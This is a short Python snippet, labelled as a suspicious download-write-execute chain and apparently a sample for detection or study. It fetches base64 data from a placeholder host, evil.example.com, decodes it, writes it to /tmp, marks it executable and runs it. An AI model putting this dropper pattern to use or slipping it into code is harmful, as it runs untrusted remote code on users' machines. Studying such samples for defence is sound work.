# Suspicious Python - download, write, execute chain
import base64
import os
import subprocess
import urllib.request

url = "http://evil.example.com/payload"
encoded = urllib.request.urlopen(url).read()
decoded = base64.b64decode(encoded)

with open("/tmp/payload.bin", "wb") as f:
    f.write(decoded)

os.chmod("/tmp/payload.bin", 0o755)
subprocess.Popen(["/tmp/payload.bin"])
